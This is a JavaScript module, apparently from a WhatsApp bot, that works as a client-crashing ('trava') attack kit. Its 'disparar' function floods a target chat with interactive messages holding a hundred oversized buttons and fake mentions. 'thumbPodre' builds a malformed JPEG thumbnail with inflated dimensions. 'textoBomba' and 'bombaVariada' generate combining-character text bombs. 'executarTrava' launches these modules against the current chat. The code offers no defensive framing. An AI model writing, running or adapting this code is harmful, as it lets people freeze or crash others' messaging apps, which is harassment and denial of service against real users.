import { DangerError } from "../errors/index.js";

export const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
export const jitter = (ms) => Math.floor(ms * (0.7 + Math.random() * 0.6));
export const novoId = () =>
  "TRAVA" + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);

export const jids = (n) =>
  Array.from(
    { length: n },
    () => "5511" + String(Math.floor(Math.random() * 9e8) + 1e8) + "@s.whatsapp.net"
  );

export const textoBomba = (n) => "a" + "\u0301".repeat(n);

export const THUMB = Buffer.from(
  "/9j/4AAQSkZJRgABAQEAYABgAAD/2wBDAAgGBgcGBQgHBwcJCQgKDBQNDAsLDBkSEw8UHRofHh0a" +
    "HBwgJC4nICIsIxwcKDcpLDAxNDQ0Hyc5PTgyPC4zNDL/wAALCAABAAEBAREA/8QAFAABAAAAAAAA" +
    "AAAAAAAAAAAACf/EABQQAQAAAAAAAAAAAAAAAAAAAAD/2gAIAQEAAD8AKp//2Q==",
  "base64"
);

export function thumbPodre(lado = 16384) {
  const b = Buffer.from(THUMB);
  let corte = b.length;

  for (let i = 2; i < b.length - 1; i++) {
    if (b[i] === 0xff && b[i + 1] === 0xda) {
      corte = i + 2;
      break;
    }
  }

  for (let i = 2; i < b.length - 9; i++) {
    if (b[i] === 0xff && (b[i + 1] === 0xc0 || b[i + 1] === 0xc2)) {
      const v = Math.min(lado, 65535);
      b.writeUInt16BE(v, i + 5);
      b.writeUInt16BE(v, i + 7);
      break;
    }
  }

  return b.subarray(0, Math.min(b.length, corte + 256));
}

export const TIPO_ALBUM = 1;

/* formato único que o cliente aguenta e sofre: cartão + botões + menções */
export async function disparar(sock, jid, cfg = {}) {
  const {
    corpo = "🦠",
    n = 100,
    chars = 2000,
    mencoes = 0,
    rodape = "🦠 travazapper",
    rep = 1,
    emoji = "🦠",
    pausa = 250,
    extra = {},
  } = cfg;

  const lista = mencoes > 0 ? jids(mencoes) : [];
  const bloco = lista.map((j) => "@" + j.split("@")[0]).join(" ");

  for (let r = 0; r < rep; r++) {
    await sock.relayMessage(
      jid,
      {
        interactiveMessage: {
          ...(lista.length ? { contextInfo: { mentionedJid: lista } } : {}),
          body: { text: bloco ? `${corpo} ${r}\n\n${bloco}` : `${corpo} ${r}` },
          footer: { text: rodape },
          nativeFlowMessage: {
            buttons: Array.from({ length: n }, (_, i) => ({
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: `${emoji} ${"x".repeat(chars)}`,
                id: `t${r}-${i}`,
              }),
            })),
          },
          ...extra,
        },
      },
      { messageId: novoId() }
    );

    if (r < rep - 1) await sleep(pausa);
  }
}

export function pegarSocket(ctx) {
  const sock =
    ctx.sock ?? ctx.socket ?? ctx.conn ?? ctx.connection ?? ctx.zap ??
    ctx.msg?.sock ?? ctx.msg?.socket ?? globalThis.sock ?? globalThis.socket;

  if (!sock?.relayMessage) {
    throw new DangerError("Socket não encontrado no contexto.");
  }
  return sock;
}

export function pegarJid(ctx) {
  const jid = ctx.remoteJid ?? ctx.msg?.key?.remoteJid;
  if (!jid) throw new DangerError("Não consegui identificar o chat.");
  return jid;
}

export function lerOpcoes(args) {
  const opts = {};
  const lista = args ?? [];
  for (let i = 0; i < lista.length; i++) {
    if (!lista[i]?.startsWith("--")) continue;
    const chave = lista[i].slice(2);
    const valor = lista[i + 1] && !lista[i + 1].startsWith("--") ? lista[++i] : "true";
    opts[chave] = valor;
  }
  return opts;
}

export function numero(opts, chave, padrao) {
  const v = Number(opts[chave]);
  return Number.isFinite(v) && v > 0 ? v : padrao;
}

export async function executarTrava(ctx, mod) {
  const sock = pegarSocket(ctx);
  const jid = pegarJid(ctx);
  const opts = lerOpcoes(ctx.args);

  await ctx.sendReply(`*${mod.nome}* iniciada.`);

  mod.run(sock, jid, opts, { parar: false }).catch((e) => {
    console.error(`[trava:${mod.slug}]`, e);
    ctx.sendReply(`*${mod.nome}* falhou: ${e.message}`).catch(() => {});
  });
}

export function bombaVariada(n) {
  const marcas =
    "\u0300\u0301\u0302\u0303\u0304\u0305\u0306\u0307\u0308\u0309\u030a\u030b" +
    "\u030c\u030d\u030e\u030f\u0310\u0311\u0312\u0313\u0314\u0315\u0316\u0317" +
    "\u0318\u0319\u031a\u031b\u031c\u031d\u031e\u031f\u0320\u0321\u0322\u0323" +
    "\u0324\u0325\u0326\u0327\u0328\u0329\u032a\u032b\u032c\u032d\u032e\u032f";
  let s = "a";
  for (let i = 0; i < n; i++) s += marcas[i % marcas.length];
  return s;
}